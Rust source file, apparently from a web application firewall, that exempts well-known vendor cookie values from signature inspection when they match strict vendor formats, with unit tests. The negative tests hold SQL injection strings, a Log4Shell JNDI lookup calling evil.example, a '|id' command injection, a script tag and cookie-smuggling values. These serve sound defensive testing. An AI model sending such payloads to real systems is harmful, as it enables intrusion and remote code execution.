//! Well-known third-party vendor cookies whose values signature rules do not inspect unless
//! `signatures.inspectVendorCookies` is set or the matched operation declares the cookie.
//!
//! These cookies are written and read by a vendor's script or edge service (bot managers,
//! analytics, consent strings), not by the protected application. Their values are opaque,
//! vendor-formatted blobs that look like shell or SQL syntax to CRS rules: the Akamai Bot
//! Manager sensor cookie `_abck` carries `~-1~` separators that CRS rule 932270 (Unix shell
//! expression) reads as tilde expansion, and Mixpanel stores URL-encoded JSON that rule 942550
//! (JSON-based SQL injection) matches.
//!
//! A value is skipped only when the cookie name is on the list **and** the value has that
//! vendor's format ([`skips_value`]): a strict per-vendor check of the character set, the
//! structure and the length. The checked formats contain no `,`, `;`, whitespace or quote,
//! so a value that a legacy cookie parser would split into further cookies is never skipped.
//! A value with any other shape is scanned like every other cookie. Only the values are
//! skipped as cookie values: the rules that read every header value still read them (the
//! engine passes them as the header field `cookie:vendor`, because the CRS rules that read
//! both cookies and headers exclude the `Cookie` header itself), and cookie names, the raw
//! `Cookie` header for rules that read it, OpenAPI validation and virtual patches are
//! unchanged.
//!
//! A name matches an entry exactly (cookie names are case-sensitive), or, for an entry with one
//! `*`, when it starts with the part before the `*` and ends with the part after it.

/// The built-in list: name pattern and the vendor that sets it.
pub const VENDOR_COOKIES: [(&str, &str); 11] = [
    ("_abck", "Akamai Bot Manager"),
    ("ak_bmsc", "Akamai Bot Manager"),
    ("bm_sz", "Akamai Bot Manager"),
    ("bm_sv", "Akamai Bot Manager"),
    ("bm_mi", "Akamai Bot Manager"),
    ("mp_*_mixpanel", "Mixpanel"),
    ("usprivacy", "IAB US Privacy string"),
    ("anj", "Xandr (AppNexus)"),
    ("_parsely_session", "Parse.ly"),
    ("_parsely_visitor", "Parse.ly"),
    ("_parsely_slot_click", "Parse.ly"),
];

/// Longest value of any listed cookie that is skipped.
pub const MAX_VALUE_BYTES: usize = 4096;

/// True when `name` is on the built-in vendor cookie list.
pub fn is_vendor_cookie(name: &[u8]) -> bool {
    VENDOR_COOKIES
        .iter()
        .any(|(pattern, _)| name_matches(pattern, name))
}

fn name_matches(pattern: &str, name: &[u8]) -> bool {
    let p = pattern.as_bytes();
    match pattern.find('*') {
        None => name == p,
        Some(i) => {
            let (prefix, suffix) = (&p[..i], &p[i + 1..]);
            let middle = name
                .strip_prefix(prefix)
                .and_then(|r| r.strip_suffix(suffix));
            middle.is_some_and(|m| {
                !m.is_empty()
                    && m.len() <= 64
                    && m.iter().all(|b| b.is_ascii_alphanumeric() || *b == b'_')
            })
        }
    }
}

/// True when the cookie `name` is on the list and `value` (with one pair of surrounding
/// double quotes already removed) has the format of the vendor that sets it:
///
/// - Akamai Bot Manager (`_abck`, `ak_bmsc`, `bm_sz`, `bm_sv`, `bm_mi`): 32 uppercase hex
///   digits, then `~`-separated base64 fields (`_abck`: exactly six fields, which may also
///   hold `-` and `|`);
/// - Mixpanel (`mp_<project>_mixpanel`): a percent-encoded JSON object (`%7B...%7D`, only
///   letters, digits, `%`, `-`, `.`, `_` as written) whose decoded text is printable ASCII
///   without `'`, `<`, `>`, `(`, `)`, `;`, `|`, `` ` ``, `!`, `*`, `#`, `~`, `^`, `${` or a
///   `\u` escape;
/// - IAB US Privacy string (`usprivacy`): `1` followed by three of `Y`, `N`, `-`;
/// - Xandr (`anj`): the fixed prefix `dTM7k!M4` followed by the vendor's printable alphabet
///   (ASCII letters, digits and ``!#$%'()*+-./:<=>?@[]^_` ``: no space, quote, comma,
///   semicolon, backslash, braces, `|`, `~` or `&`). The alphabet is that of an opaque
///   encoding and still holds characters CRS rules read as markup or SQL, so the rules that
///   read every header value remain the check for this cookie;
/// - Parse.ly (`_parsely_session`, `_parsely_visitor`, `_parsely_slot_click`): a JSON object
///   with percent-encoded quotes and commas whose decoded text has no space, `'`, `<`, `>`,
///   `(`, `)`, `;`, `|`, `` ` ``, `!`, `~`, `^`, `$` or `\u` escape.
///
/// Every value is at most [`MAX_VALUE_BYTES`] long.
pub fn skips_value(name: &[u8], value: &[u8]) -> bool {
    if value.is_empty() || value.len() > MAX_VALUE_BYTES {
        return false;
    }
    match name {
        b"_abck" => akamai(value, true),
        b"ak_bmsc" | b"bm_sz" | b"bm_sv" | b"bm_mi" => akamai(value, false),
        b"usprivacy" => {
            value.len() == 4
                && value[0] == b'1'
                && value[1..]
                    .iter()
                    .all(|b| matches!(b, b'Y' | b'N' | b'y' | b'n' | b'-'))
        }
        b"anj" => xandr(value),
        b"_parsely_session" | b"_parsely_visitor" | b"_parsely_slot_click" => parsely(value),
        n if name_matches("mp_*_mixpanel", n) => mixpanel(value),
        _ => false,
    }
}

fn is_base64(b: u8) -> bool {
    b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'=')
}

fn akamai(v: &[u8], abck: bool) -> bool {
    let Some((head, rest)) = v.split_at_checked(32) else {
        return false;
    };
    if !head
        .iter()
        .all(|b| b.is_ascii_digit() || (b'A'..=b'F').contains(b))
        || rest.first() != Some(&b'~')
    {
        return false;
    }
    let fields = &rest[1..];
    if abck {
        fields.split(|b| *b == b'~').count() == 5
            && fields
                .iter()
                .all(|b| is_base64(*b) || matches!(b, b'~' | b'-' | b'|'))
    } else {
        !fields.is_empty() && fields.iter().all(|b| is_base64(*b) || *b == b'~')
    }
}

fn xandr(v: &[u8]) -> bool {
    let Some(rest) = v.strip_prefix(b"dTM7k!M4") else {
        return false;
    };
    let alphabet = |b: u8| {
        b.is_ascii_alphanumeric()
            || matches!(
                b,
                b'!' | b'#'
                    | b'$'
                    | b'%'
                    | b'\''
                    | b'('
                    | b')'
                    | b'*'
                    | b'+'
                    | b'-'
                    | b'.'
                    | b'/'
                    | b':'
                    | b'<'
                    | b'='
                    | b'>'
                    | b'?'
                    | b'@'
                    | b'['
                    | b']'
                    | b'^'
                    | b'_'
                    | b'`'
            )
    };
    !rest.is_empty() && rest.iter().all(|b| alphabet(*b))
}

/// `v` with `%XX` decoded once, or `None` for a `%` without two hex digits.
fn percent_decoded(v: &[u8]) -> Option<Vec<u8>> {
    let hex = |b: u8| (b as char).to_digit(16);
    let mut out = Vec::with_capacity(v.len());
    let mut i = 0;
    while i < v.len() {
        if v[i] == b'%' {
            let hi = hex(*v.get(i + 1)?)?;
            let lo = hex(*v.get(i + 2)?)?;
            out.push(u8::try_from(hi * 16 + lo).ok()?);
            i += 3;
        } else {
            out.push(v[i]);
            i += 1;
        }
    }
    Some(out)
}

/// The decoded text is a JSON object of printable ASCII (and line feeds when `newline`) without
/// any byte of `forbidden`, `${` or a `\u` escape.
fn json_object_text(text: &[u8], forbidden: &[u8], newline: bool) -> bool {
    text.iter()
        .all(|b| (0x20..0x7f).contains(b) || (newline && *b == b'\n'))
        && !text.iter().any(|b| forbidden.contains(b))
        && !text.windows(2).any(|w| w == b"${" || w == b"\\u")
        && serde_json::from_slice::<serde_json::Value>(text).is_ok_and(|j| j.is_object())
}

fn mixpanel(v: &[u8]) -> bool {
    v.starts_with(b"%7B")
        && v.ends_with(b"%7D")
        && v.iter()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'%' | b'-' | b'.' | b'_'))
        && percent_decoded(v).is_some_and(|t| json_object_text(&t, b"'<>();|`!*#~^", true))
}

fn parsely(v: &[u8]) -> bool {
    v.first() == Some(&b'{')
        && v.last() == Some(&b'}')
        && v.iter().all(|b| {
            b.is_ascii_alphanumeric()
                || matches!(
                    b,
                    b'%' | b'-'
                        | b'.'
                        | b'_'
                        | b'{'
                        | b'}'
                        | b'['
                        | b']'
                        | b':'
                        | b'/'
                        | b'='
                        | b'?'
                        | b'&'
                        | b'#'
                        | b'@'
                        | b'+'
                        | b'*'
                )
        })
        && percent_decoded(v).is_some_and(|t| json_object_text(&t, b" '<>();|`!~^$", false))
}

#[cfg(test)]
mod tests {
    use super::*;

    const ABCK: &str = "FB3B65EAE4F826BEADB5E0B24410B884~-1~YAAQuBFFdkuSsVGSAQAAXYmjWwycHV8Ltwk+xp6e7h8A/4vwYVfq==~-1~||0||~1719751110";
    const BMSC: &str = "7F39598BDCB3A6017187462A528C9C3E~000000000000000000000000000000~YAAQfSE1F8uo9XiSAQAAkYYw+R/mAidzG==";
    const MIXPANEL: &str = "%7B%22distinct_id%22%3A%20%2219275e0e3c7199-00a2a5e1%22%2C%22%24device_id%22%3A%20%2219275e0e%22%2C%22%24initial_referrer%22%3A%20%22https%3A%2F%2Fwww.example.com%2F%3Fq%3D1%26r%3D2%22%2C%22bc_id_cache%22%3A%20%22%7B%5C%22email%5C%22%3A179535617%7D%22%7D";
    const PARSELY: &str = "{%22sid%22:1%2C%22surl%22:%22https://www.example.com/a?b=c&d=e#f%22%2C%22sref%22:%22%22%2C%22sts%22:1728317175933%2C%22slts%22:0}";
    const ANJ: &str = "dTM7k!M4/8CxrEQF']wIg2In5uCB>9!]taRKG]h<9Rkfl9RrTqOOkfz";

    #[test]
    fn names() {
        for n in [
            "_abck",
            "bm_sz",
            "ak_bmsc",
            "mp_0123456789abcdef0123456789abcdef_mixpanel",
            "mp_forever21_mixpanel",
            "usprivacy",
            "anj",
            "_parsely_session",
            "_parsely_visitor",
            "_parsely_slot_click",
        ] {
            assert!(is_vendor_cookie(n.as_bytes()), "{n}");
        }
        for n in [
            "_ABCK",
            "_abck2",
            "x_abck",
            "session",
            "JSESSIONID",
            "mp_mixpanel",
            "mp__mixpanel",
            "mp_x_mixpanel_",
            "mp_a-b_mixpanel",
            "mp_a.b_mixpanel",
            "_parsely",
            "_parsely_x",
            "_parsely_anything",
            "us_privacy",
            "",
        ] {
            assert!(!is_vendor_cookie(n.as_bytes()), "{n}");
        }
    }

    #[test]
    fn vendor_formats_are_skipped() {
        for (n, v) in [
            ("_abck", ABCK),
            ("ak_bmsc", BMSC),
            ("bm_sz", BMSC),
            ("bm_sv", BMSC),
            ("bm_mi", BMSC),
            ("mp_forever21_mixpanel", MIXPANEL),
            ("usprivacy", "1YNN"),
            ("usprivacy", "1---"),
            ("anj", ANJ),
            ("_parsely_session", PARSELY),
            (
                "_parsely_visitor",
                "{%22id%22:%22pid=d4f37043-dcd9%22%2C%22session_count%22:1}",
            ),
        ] {
            assert!(skips_value(n.as_bytes(), v.as_bytes()), "{n}={v}");
        }
    }

    #[test]
    fn other_values_are_scanned() {
        let sqli = "1' UNION SELECT password FROM users--";
        let mixpanel_sqli =
            "%7B%22distinct_id%22%3A%20%221%27%20UNION%20SELECT%20password%20FROM%20users--%22%7D";
        let long_abck = format!(
            "{}~-1~{}~-1~-1~-1",
            &ABCK[..32],
            "A".repeat(MAX_VALUE_BYTES)
        );
        for (n, v) in [
            ("_abck", sqli),
            ("_abck", "1,session=x"),
            ("_abck", &format!("{ABCK}~x")),
            ("_abck", &ABCK.to_ascii_lowercase()),
            ("_abck", &format!("{ABCK},session=x")),
            ("_abck", long_abck.as_str()),
            ("ak_bmsc", &BMSC.replace("YAAQ", "Y-|Q")),
            ("bm_sz", &format!("{BMSC} x")),
            ("usprivacy", "1YNN,session=x"),
            ("usprivacy", "1YNNN"),
            ("usprivacy", "2YNN"),
            ("usprivacy", ""),
            ("anj", "1,session=x"),
            ("anj", "dTM7k!M4${jndi:ldap://evil.example/a}"),
            ("anj", "dTM7k!M4\\x"),
            ("anj", "dTM7k!M4|id"),
            ("anj", "dTM7k!M4x,session=1"),
            ("anj", "dTM7k!M4 x"),
            ("anj", "dTM7k!M4"),
            ("mp_x_mixpanel", sqli),
            ("mp_x_mixpanel", mixpanel_sqli),
            (
                "mp_x_mixpanel",
                "%7B%22a%22%3A%22%24%7Bjndi%3Aldap%3A%2F%2Fx%7D%22%7D",
            ),
            ("mp_x_mixpanel", "%7B%22a%22%3A%22%5Cu0027%22%7D"),
            ("mp_x_mixpanel", "%7B%22a%22%3A1%7D,session=x"),
            ("mp_x_mixpanel", "%7B%22a%22%3A1%2C%7D"),
            ("mp_x_mixpanel", "%7B%22a%22%3A%3Cb%3E%7D"),
            ("mp_x_mixpanel", "%5B1%5D"),
            ("mp_x_mixpanel", "%7B%ZZ%7D"),
            ("_parsely_session", "{%22a%22:%22%3Cscript%3E%22}"),
            ("_parsely_session", "{%22a%22:%22x%27 OR 1=1%22}"),
            ("_parsely_session", "{%22a%22:1},session=x"),
            ("_parsely_x", PARSELY),
            ("session", ABCK),
        ] {
            assert!(!skips_value(n.as_bytes(), v.as_bytes()), "{n}={v}");
        }
    }
}
